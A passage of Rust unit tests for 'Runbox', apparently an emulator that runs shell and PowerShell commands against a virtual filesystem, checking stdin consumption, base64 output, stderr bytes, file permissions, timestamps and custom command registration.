    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "bash -c 'printf first'; bash -c 'read x; echo \"$x\"'; /usr/bin/base64".into(),
            ],
            command_line: "bash -c inherited-input".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"foo\nxyz".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["firstfoo", "eHl6"]);
}

#[test]
fn bash_script_read_from_stdin_reports_consumption() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let input = b"printf hi";
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: Vec::new(),
            command_line: "bash".into(),
            origin: "test".into(),
            depth: 0,
            stdin: input.to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdin_consumed, Some(input.len()));
}

#[test]
fn posix_wrapper_propagates_child_stdin_consumption() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "/usr/bin/nohup bash -c 'read x; echo \"$x\"'; /usr/bin/base64".into(),
            ],
            command_line: "bash -c wrapper-input".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"foo\nxyz".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["foo", "eHl6"]);
}

#[test]
fn linux_identity_commands_do_not_consume_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "/usr/bin/whoami; /usr/bin/base64".into()],
            command_line: "bash -c identity-input".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"xyz".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["analysis", "eHl6"]);
}

#[test]
fn base64_file_operand_does_not_consume_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .write_file("/tmp/input", b"hello", false, Engine::Bash, 0)
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "/usr/bin/base64 /tmp/input; /usr/bin/base64".into(),
            ],
            command_line: "bash -c base64-file".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"xyz".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["aGVsbG8=", "eHl6"]);
}

#[test]
fn posix_base64_empty_input_produces_no_stdout_bytes() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "/usr/bin/base64".into(),
            args: Vec::new(),
            command_line: "/usr/bin/base64".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert!(result.stdout.is_empty());
    assert_eq!(result.stdout, b"");
}

#[test]
fn nested_bash_preserves_binary_stderr() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "bash -c 'printf AP8= | base64 -d 1>&2' 2>/tmp/err".into(),
            ],
            command_line: "bash -c nested-binary-stderr".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(
        runbox.host_mut().read_file("/tmp/err", Engine::Bash, 0),
        Some(vec![0, 0xff])
    );
}

#[test]
fn process_result_exposes_exact_bash_stderr_bytes() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "printf AP8= | base64 -d 1>&2; printf xyz 1>&2".into(),
            ],
            command_line: "bash -c binary-stderr".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stderr, b"\0\xffxyz");
}

#[test]
fn powershell_child_preserves_nested_process_stderr_bytes() {
    for (trace_limit, scheduled) in [(0, false), (100, false), (0, true), (100, true)] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_trace_events: trace_limit,
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file("/tmp/nested.sh", b"printf AP8KQQ0KQg== | base64 -d 1>&2")
            .unwrap();
        let intent = ProcessIntent {
            program: "pwsh".into(),
            args: vec![
                "-command".into(),
                "Write-Error before; & 'bash' '/tmp/nested.sh'; Write-Error after".into(),
            ],
            command_line: "pwsh -command nested-binary-stderr".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .unwrap()
                .unwrap()
                .result
                .unwrap()
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_eq!(
            result.stderr, b"before\n\0\xff\nA\r\nBafter\n",
            "trace {trace_limit}, scheduled {scheduled}"
        );
    }
}

#[test]
fn powershell_stderr_byte_access_preserves_line_drain_and_redirection() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/nested.sh", b"printf AP8KQQ0KQg== | base64 -d 1>&2")
        .unwrap();
    let mut emulator = PowerShellEmulator::new();
    emulator
        .emulate(
            "Write-Error before; & 'bash' '/tmp/nested.sh'; Write-Error after",
            &mut runbox,
            0,
        )
        .unwrap();
    assert_eq!(emulator.stderr_bytes(), b"before\n\0\xff\nA\r\nBafter\n");
    assert_eq!(
        emulator.drain_stderr(),
        ["before", "\0\u{fffd}", "A", "B", "after"]
    );
    assert!(emulator.stderr_bytes().is_empty());

    emulator
        .emulate("& 'bash' '/tmp/nested.sh' 2>/tmp/errors", &mut runbox, 0)
        .unwrap();
    assert!(emulator.stderr_bytes().is_empty());
}

#[test]
fn posix_utilities_distinguish_unreadable_file_operands() {
    for (mut runbox, program) in [
        (Runbox::new_linux(AnalysisLimits::default()), "base64"),
        (Runbox::new_macos(AnalysisLimits::default()), "base64"),
        (Runbox::new_linux(AnalysisLimits::default()), "crontab"),
    ] {
        runbox
            .host_mut()
            .add_virtual_file("/tmp/secret", b"private")
            .unwrap();
        runbox
            .host_mut()
            .set_virtual_file_mode("/tmp/secret", 0o000)
            .unwrap();
        let result = runbox
            .process_request(ProcessIntent {
                program: program.into(),
                args: vec!["secret".into()],
                command_line: format!("{program} secret"),
                origin: "test".into(),
                depth: 0,
                stdin: b"unread".to_vec(),
                current_directory: "/tmp".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.exit_code, 1, "{program}");
        assert_eq!(result.stdin_consumed, Some(0), "{program}");
        assert!(result.stdout.is_empty(), "{program}");
        assert!(
            result
                .stderr_lines()
                .iter()
                .any(|line| line.contains("Permission denied")),
            "{program}: {:?}",
            result.stderr_lines()
        );
        assert!(runbox.host().snapshot().artifacts.is_empty());
    }
}

#[test]
fn posix_base64_missing_file_fails_without_reading_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "/usr/bin/base64 /tmp/nope || echo failed; /usr/bin/base64".into(),
            ],
            command_line: "bash -c missing-base64-file".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"xyz".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["failed", "eHl6"]);
    assert!(result
        .stderr_lines()
        .iter()
        .any(|line| line.contains("/tmp/nope")));
}

#[test]
fn linux_external_directory_reads_update_access_timestamps() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/walk/open/file", b"open")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_directory("/tmp/walk/locked")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_directory_mode("/tmp/walk/locked", 0o100)
        .unwrap();
    let original = emulator_core::VirtualTimestamps {
        created_millis: 10,
        modified_millis: 20,
        accessed_millis: 30,
    };
    for path in ["/tmp/walk", "/tmp/walk/open", "/tmp/walk/locked"] {
        runbox
            .host_mut()
            .set_virtual_directory_timestamps(path, original)
            .unwrap();
    }
    let intent = |program: &str| ProcessIntent {
        program: format!("/usr/bin/{program}"),
        args: vec!["/tmp/walk".into()],
        command_line: format!("{program} /tmp/walk"),
        origin: "test".into(),
        depth: 0,
        stdin: Vec::new(),
        current_directory: "/tmp".into(),
        causes: Vec::new(),
    };
    runbox.process_request(intent("ls")).unwrap().unwrap();
    let updated = emulator_core::VirtualTimestamps {
        accessed_millis: runbox.virtual_time().unix_millis,
        ..original
    };
    assert_eq!(
        runbox.host().virtual_directory_timestamps("/tmp/walk"),
        Some(updated)
    );
    assert_eq!(
        runbox.host().virtual_directory_timestamps("/tmp/walk/open"),
        Some(original)
    );
    runbox
        .host_mut()
        .set_virtual_directory_timestamps("/tmp/walk", original)
        .unwrap();
    runbox.process_request(intent("find")).unwrap().unwrap();
    for path in ["/tmp/walk", "/tmp/walk/open"] {
        assert_eq!(
            runbox.host().virtual_directory_timestamps(path),
            Some(updated)
        );
    }
    assert_eq!(
        runbox
            .host()
            .virtual_directory_timestamps("/tmp/walk/locked"),
        Some(original)
    );
}

#[test]
fn posix_external_chmod_reports_file_parent_and_continues() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/parent", b"")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file("/tmp/target", b"")
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: "/usr/bin/chmod".into(),
            args: vec![
                "700".into(),
                "/tmp/parent/../target".into(),
                "/tmp/target".into(),
            ],
            command_line: "chmod 700 /tmp/parent/../target /tmp/target".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/tmp".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 1);
    assert!(result
        .stderr_lines()
        .iter()
        .any(|line| line.contains("Not a directory")));
    assert_eq!(runbox.host().virtual_file_mode("/tmp/target"), Some(0o700));
}

#[test]
fn linux_external_ls_and_find_report_file_parent_components() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/parent", b"")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file("/tmp/other", b"")
        .unwrap();
    for (program, code) in [("ls", 2), ("find", 1)] {
        let intent = ProcessIntent {
            program: format!("/usr/bin/{program}"),
            args: vec!["/tmp/parent/../other".into()],
            command_line: format!("{program} /tmp/parent/../other"),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/tmp".into(),
            causes: Vec::new(),
        };
        let result = runbox.process_request(intent).unwrap().unwrap();
        assert_eq!(result.exit_code, code, "{program}");
        assert!(result.stdout.is_empty(), "{program}");
        assert!(
            result
                .stderr_lines()
                .iter()
                .any(|line| line.contains("Not a directory")),
            "{program}: {:?}",
            result.stderr_lines()
        );
    }
}

#[test]
fn linux_external_find_does_not_traverse_denied_directories() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/walk/open/file", b"open")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file("/tmp/walk/locked/secret", b"secret")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_directory_mode("/tmp/walk/locked", 0o100)
        .unwrap();
    let intent = |path: &str| ProcessIntent {
        program: "/usr/bin/find".into(),
        args: vec![path.into()],
        command_line: format!("find {path}"),
        origin: "test".into(),
        depth: 0,
        stdin: b"unread".to_vec(),
        current_directory: "/tmp".into(),
        causes: Vec::new(),
    };
    let result = runbox.process_request(intent("walk")).unwrap().unwrap();
    assert_eq!(result.exit_code, 1);
    assert_eq!(result.stdin_consumed, Some(0));
    assert_eq!(
        result.stdout_lines(),
        [
            "/tmp/walk",
            "/tmp/walk/locked",
            "/tmp/walk/open",
            "/tmp/walk/open/file"
        ]
    );
    assert!(result
        .stderr_lines()
        .iter()
        .any(|line| line.contains("Permission denied")));

    let mut matching = intent("walk");
    matching.args.extend(["-name".into(), "file".into()]);
    let matching = runbox.process_request(matching).unwrap().unwrap();
    assert_eq!(matching.exit_code, 1);
    assert_eq!(matching.stdout_lines(), ["/tmp/walk/open/file"]);

    let file = runbox
        .process_request(intent("walk/open/file"))
        .unwrap()
        .unwrap();
    assert_eq!(file.exit_code, 0);
    assert_eq!(file.stdout_lines(), ["/tmp/walk/open/file"]);
    let missing = runbox.process_request(intent("missing")).unwrap().unwrap();
    assert_eq!(missing.exit_code, 1);
    assert!(missing
        .stderr_lines()
        .iter()
        .any(|line| line.contains("No such file")));
}

#[test]
fn linux_external_ls_honors_directory_and_file_access() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/locked/secret", b"secret")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_directory_mode("/tmp/locked", 0o100)
        .unwrap();
    let intent = |path: &str| ProcessIntent {
        program: "/usr/bin/ls".into(),
        args: vec![path.into()],
        command_line: format!("ls {path}"),
        origin: "test".into(),
        depth: 0,
        stdin: b"unread".to_vec(),
        current_directory: "/tmp".into(),
        causes: Vec::new(),
    };
    let denied = runbox.process_request(intent("locked")).unwrap().unwrap();
    assert_eq!(denied.exit_code, 2);
    assert!(denied.stdout.is_empty());
    assert_eq!(denied.stdin_consumed, Some(0));
    assert!(denied
        .stderr_lines()
        .iter()
        .any(|line| line.contains("Permission denied")));

    let file = runbox
        .process_request(intent("locked/secret"))
        .unwrap()
        .unwrap();
    assert_eq!(file.exit_code, 0);
    assert_eq!(file.stdout_lines(), ["locked/secret"]);

    runbox
        .host_mut()
        .set_virtual_directory_mode("/tmp/locked", 0o400)
        .unwrap();
    let listing = runbox.process_request(intent("locked")).unwrap().unwrap();
    assert_eq!(listing.exit_code, 0);
    assert_eq!(listing.stdout_lines(), ["secret"]);
    let denied = runbox
        .process_request(intent("locked/secret"))
        .unwrap()
        .unwrap();
    assert_eq!(denied.exit_code, 2);
    assert!(denied
        .stderr_lines()
        .iter()
        .any(|line| line.contains("Permission denied")));

    let missing = runbox.process_request(intent("missing")).unwrap().unwrap();
    assert_eq!(missing.exit_code, 2);
    assert!(missing
        .stderr_lines()
        .iter()
        .any(|line| line.contains("No such file")));
}

#[test]
fn linux_external_ls_root_excludes_root_itself() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "/usr/bin/ls".into(),
            args: vec!["/".into()],
            command_line: "ls /".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    assert!(!result.stdout_lines().iter().any(String::is_empty));
}

#[test]
fn linux_file_utilities_do_not_consume_stdin() {
    for command in [
        "/usr/bin/find /tmp -name nonexistent",
        "/usr/bin/chmod 600 /tmp/known",
        "/usr/bin/ls /tmp/known",
    ] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox
            .host_mut()
            .write_file("/tmp/known", b"data", false, Engine::Bash, 0)
            .unwrap();
        let result = runbox
            .process_request(ProcessIntent {
                program: "bash".into(),
                args: vec!["-c".into(), format!("{command}; /usr/bin/base64")],
                command_line: "bash -c file-utility-input".into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"xyz".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(
            result.stdout_lines().last().map(String::as_str),
            Some("eHl6"),
            "{command}"
        );
    }
}

#[test]
fn crontab_file_operand_does_not_consume_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .write_file("/tmp/cron", b"* * * * * echo hi\n", false, Engine::Bash, 0)
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "/usr/bin/crontab /tmp/cron; /usr/bin/base64".into(),
            ],
            command_line: "bash -c crontab-file".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"xyz".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["eHl6"]);
}

#[test]
fn crontab_missing_file_fails_without_reading_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "/usr/bin/crontab /tmp/nope || echo failed; /usr/bin/base64".into(),
            ],
            command_line: "bash -c missing-crontab-file".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"xyz".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout_lines(), ["failed", "eHl6"]);
    assert!(result
        .stderr_lines()
        .iter()
        .any(|line| line.contains("/tmp/nope")));
    assert!(runbox.host().snapshot().artifacts.is_empty());
}

#[test]
fn process_results_expose_primary_byte_streams() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "printf AP8= | base64 -d; printf xyz 1>&2".into(),
            ],
            command_line: "bash -c binary-streams".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"\0\xff");
    assert_eq!(result.stderr, b"xyz");
    assert_eq!(result.stderr_lines(), ["xyz"]);
}

struct TestCommand;

impl crate::CommandHandler for TestCommand {
    fn execute(
        &self,
        intent: &ProcessIntent,
        host: &mut dyn Host,
    ) -> Result<ProcessResult, emulator_core::HostError> {
        assert_eq!(intent.args, ["argument"]);
        assert_eq!(intent.current_directory, "/tmp");
        host.write_file(
            "/tmp/extension",
            &intent.stdin,
            false,
            Engine::Runbox,
            intent.depth,
        )?;
        Ok(ProcessResult {
            stdout: vec![0, 0xff],
            stderr: b"error".to_vec(),
            exit_code: 17,
            stdin_consumed: Some(1),
            causes: vec![emulator_core::CausalEntity::VirtualFile {
                path: "/tmp/extension".into(),
            }],
        })
    }
}

fn extension_intent() -> ProcessIntent {
    ProcessIntent {
        program: "/usr/bin/CUSTOM".into(),
        args: vec!["argument".into()],
        command_line: "CUSTOM argument".into(),
        origin: "test".into(),
        depth: 0,
        stdin: b"input".to_vec(),
        current_directory: "/tmp".into(),
        causes: vec![emulator_core::CausalEntity::VirtualFile {
            path: "/tmp/source".into(),
        }],
    }
}

#[test]
fn registered_command_preserves_context_bytes_and_causality() {
    for max_trace_events in [0, 100] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_trace_events,
            ..AnalysisLimits::default()
        });
        runbox.register_command("custom", TestCommand);
        let result = runbox.process_request(extension_intent()).unwrap().unwrap();
        assert_eq!(result.stdout, b"\0\xff");
        assert_eq!(result.stderr, b"error");
        assert_eq!(result.exit_code, 17);
        assert_eq!(result.stdin_consumed, Some(1));
        assert_eq!(result.causes.len(), 2);
        assert_eq!(
            runbox
                .host_mut()
                .read_file("/tmp/extension", Engine::Runbox, 0),
            Some(b"input".to_vec())
        );
    }
}

#[test]
fn registered_command_runs_in_scheduled_dispatch_and_can_be_removed() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox.register_command("/somewhere/custom", TestCommand);
    runbox.process_intent(extension_intent()).unwrap();
    let result = runbox
        .run_next_process_slice()
        .unwrap()
        .unwrap()
        .result
        .unwrap();
    assert_eq!(result.stdout, b"\0\xff");
    assert_eq!(result.exit_code, 17);
    assert_eq!(result.causes.len(), 2);
    assert!(runbox.unregister_command("CUSTOM"));
    assert!(!runbox.unregister_command("custom"));
    assert_eq!(
        runbox
            .process_request(extension_intent())
            .unwrap()
            .unwrap()
            .exit_code,
        1
    );
}

struct TextCommand;

impl crate::CommandHandler for TextCommand {
    fn execute(
        &self,
        _intent: &ProcessIntent,
        _host: &mut dyn Host,
    ) -> Result<ProcessResult, emulator_core::HostError> {
        Ok(ProcessResult {
            stdout: b"custom output\n".to_vec(),
            stderr: b"custom error\n".to_vec(),
            ..ProcessResult::default()
        })
    }
}

#[test]
fn registered_command_overrides_builtin_and_exposes_output_in_snapshot() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox.register_command("whoami", TextCommand);
    let result = runbox
        .emulate(RunboxInput::RawCommand("whoami".into()))
        .unwrap();
    for (stream, message) in [("stdout", "custom output"), ("stderr", "custom error")] {
        assert!(result.snapshot.trace.iter().any(|event| {
            event.kind == EventKind::Output
                && event.message == message
                && event.data.get("stream").map(String::as_str) == Some(stream)
        }));
    }
    assert!(runbox.unregister_command("whoami"));
    let result = runbox
        .emulate(RunboxInput::RawCommand("whoami".into()))
        .unwrap();
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| event.message == "analysis"));
}

struct LimitedCommand;

impl crate::CommandHandler for LimitedCommand {
    fn execute(
        &self,
        _intent: &ProcessIntent,
        _host: &mut dyn Host,
    ) -> Result<ProcessResult, emulator_core::HostError> {
        Err(emulator_core::HostError::StepLimit)
    }
}

#[test]
fn registered_command_propagates_resource_limits() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox.register_command("custom", LimitedCommand);
    assert!(matches!(
        runbox.process_request(extension_intent()),
        Err(emulator_core::HostError::StepLimit)
    ));
}

#[test]
fn readonly_deletion_force_passes_through_runbox_host() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file(r"C:\file", b"data")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_file_attributes(
            r"C:\file",
            emulator_core::VirtualFileAttributes {
                read_only: true,
                ..Default::default()
            },
        )
        .unwrap();
    assert!(!runbox.delete_file(r"C:\file", Engine::Runbox, 0));
    assert!(runbox.delete_file_force(r"C:\file", Engine::Runbox, 0));
    assert!(runbox.host().deleted_files()[0].attributes.read_only);
}
#[test]
fn host_file_timestamps_are_forwarded_through_runbox() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/clock", b"clock")
        .unwrap();
    let timestamps = emulator_core::VirtualTimestamps {
        created_millis: 10,
        modified_millis: 20,
        accessed_millis: 30,
    };
    assert!(runbox
        .set_file_timestamps("/tmp/clock", timestamps, Engine::Runbox, 0)
        .unwrap());
    assert_eq!(runbox.file_timestamps("/tmp/clock"), Some(timestamps));
}

#[test]
fn host_directory_timestamps_are_forwarded_through_runbox() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_directory("/tmp/clock-dir")
        .unwrap();
    let timestamps = emulator_core::VirtualTimestamps {
        created_millis: 10,
        modified_millis: 20,
        accessed_millis: 30,
    };
    assert!(runbox
        .set_directory_timestamps("/tmp/clock-dir", timestamps, Engine::Runbox, 0)
        .unwrap());
    assert_eq!(
        runbox.directory_timestamps("/tmp/clock-dir"),
        Some(timestamps)
    );
}
